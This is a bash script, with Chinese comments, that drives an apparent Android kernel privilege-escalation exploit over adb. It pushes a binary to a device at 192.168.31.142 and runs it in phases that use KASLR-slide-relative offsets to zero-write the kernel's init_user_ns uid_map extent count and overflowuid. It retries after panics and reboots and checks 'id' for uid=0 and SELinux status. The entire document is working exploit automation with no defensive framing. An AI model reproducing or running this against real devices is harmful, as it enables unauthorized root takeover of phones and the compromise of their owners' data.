#!/bin/bash
# 目标一律用 slide 相对地址（*_REL，相对 g_text），假锁/假 task 用栈内零区
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.c6
COMMON="G12_FLOCK_SB=0x100 G12_TASK_SB=0x2000 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
NS_OFF=0x2bbc7f8      # init_user_ns.uid_map.nr_extents - 8
OV_OFF=0x2bbccf8      # overflowuid - 8
waitdev() { for t in $(seq 1 40); do timeout 10 $ADB connect >/dev/null 2>&1
  U=$(timeout 10 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "  [dev] up=${U}s"; return 0; }; sleep 8; done; echo "  [dev] TIMEOUT"; return 1; }
run_stage() { local mode=$1; shift
  timeout 90 $ADB push $BIN /data/local/tmp/glfE >/dev/null 2>&1
  timeout 20 $ADB shell 'cd /data/local/tmp && rm -f gl12.log' >/dev/null 2>&1
  timeout 150 $ADB shell "cd /data/local/tmp && $* timeout 60 ./glfE $mode > oLoop.txt 2>&1; echo rc=\$?" 2>&1 | tail -1
  sleep 4
  timeout 20 $ADB shell 'grep -aE "kaslr slide|walk-sched|stamp-done|r1-single|r1-verif|r2-|r3-|no root|ids" /data/local/tmp/gl12.log 2>/dev/null|tail -6' 2>&1; }
echo "=== PHASE A: 安全自检（0 写到栈内零区）==="
waitdev || exit 1
run_stage root "G12_R1ONLY=1 G12_R1_PC_SB=0x2ff8 G12_R1_RIGHT=0 $COMMON"
UP=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "  uptime after A: ${UP}s"
if [ -n "$UP" ] && [ "$UP" -lt 40 ] 2>/dev/null; then echo "  [A] panic ⇒ 链还没干净，停止"; exit 1; fi
echo "=== PHASE B: 两次零写（slide 相对地址）==="
for i in $(seq 1 5); do
  echo "--- attempt $i ---"; waitdev || continue
  run_stage rootd3 "G12_SKIP_R1=1 G12_R2_PC_REL=$NS_OFF G12_R2_RIGHT=0 G12_R3_PC_REL=$OV_OFF G12_R3_RIGHT=0 $COMMON"
  ID=$(timeout 20 $ADB shell 'id' 2>/dev/null|tr -d '\r'); GE=$(timeout 20 $ADB shell 'getenforce' 2>/dev/null|tr -d '\r')
  echo "  id: $ID"; echo "  getenforce: $GE"
  case "$ID" in *"uid=0("*) echo "  *** SUCCESS uid=0 ***"; break;; esac
  case "$ID" in *"uid=65534"*) echo "  [stage1 ok] 补写 overflowuid"; waitdev || continue
    run_stage root "G12_R1ONLY=1 G12_R1_PC_REL=$OV_OFF G12_R1_RIGHT=0 $COMMON"
    ID2=$(timeout 20 $ADB shell 'id' 2>/dev/null|tr -d '\r'); echo "  id(2): $ID2"
    case "$ID2" in *"uid=0("*) echo "  *** SUCCESS uid=0 ***"; break;; esac;;
  esac
done
echo "=== done ==="
